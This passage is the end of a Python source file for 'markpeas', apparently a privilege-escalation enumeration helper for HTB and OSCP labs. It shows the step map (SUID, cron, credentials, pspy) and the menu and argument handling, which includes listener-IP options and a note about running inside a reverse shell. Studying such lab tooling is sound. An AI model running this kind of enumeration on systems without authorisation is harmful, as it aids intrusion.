    3:  step_suid,
    4:  step_capabilities,
    5:  step_cron,
    6:  step_creds,
    7:  step_writable,
    8:  step_network,
    9:  step_groups,
    10: step_processes,
    11: step_tools,
    12: step_software,
    13: step_interesting_files,
    14: step_systemd,
    15: step_pspy,
}


# ─────────────────────────────────────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(prog="markpeas", description="HTB/OSCP privesc wizard")
    parser.add_argument("--lhost",   default="LHOST", help="your listener IP")
    parser.add_argument("--lport",   default="4444",  help="your listener port")
    parser.add_argument("--target",  default="",      help="target IP for loot file (e.g. 10.10.11.5)")
    parser.add_argument("--exam",    action="store_true", help="reduce low-signal output for exam use")
    parser.add_argument("--no-color", action="store_true")
    parser.add_argument("-a", "--auto", action="store_true",
                        help="run every check non-interactively (implied when stdin is not a TTY)")
    parser.add_argument("--only", default="",
                        help="comma-separated step numbers to run with --auto, e.g. 2,3,5")
    parser.add_argument("--skip", default="",
                        help="comma-separated step numbers to skip with --auto")
    parser.add_argument("--pspy", action="store_true",
                        help="include the 90s pspy watch in --auto (off by default)")
    parser.add_argument("--json", metavar="PATH", default="",
                        help="write findings as JSON (works with --auto)")
    args = parser.parse_args()

    _loot = None
    if _LOOT_AVAILABLE and args.target:
        _loot = _Loot(args.target)

    state = State(lhost=args.lhost, lport=args.lport, target=args.target,
                  exam=args.exam, _loot=_loot)

    # A dumb reverse shell has no TTY. The interactive menu would hit EOF on
    # its first input() and exit having enumerated precisely nothing — which is
    # the single most likely way to actually run this tool. Detect and auto-run.
    if args.auto or args.only or args.skip or not sys.stdin.isatty():
        if not (args.auto or args.only or args.skip):
            print(f"  {DIM('[*]')}  no TTY detected — running all checks automatically")
        _run_auto(state, args)
        return 0

    while True:
        draw_menu(state)
        print()
        try:
            raw = input("  > select > ").strip().lower()
        except (EOFError, KeyboardInterrupt):
            print()
            break

        if raw == "q":
            break

        if raw in ("0", ""):
            show_quick_wins(state)
            try: input(f"\n  {DIM('press Enter to return...')}")
            except (EOFError, KeyboardInterrupt): pass
            continue

        if raw == "s":
            settings_menu(state)
            continue

        if not raw.isdigit():
            continue

        choice = int(raw)
        if choice == 16:
            full_auto(state)
            state.ran.add(16)
        elif choice in STEP_FNS:
            state._step = choice
            STEP_FNS[choice](state)
            state.ran.add(choice)
        else:
            print(f"  {DIM('invalid')}")
            continue

        try:
            input(f"\n  {DIM('> press Enter to return to menu...')}")
        except (EOFError, KeyboardInterrupt):
            print()


if __name__ == "__main__":
    main()
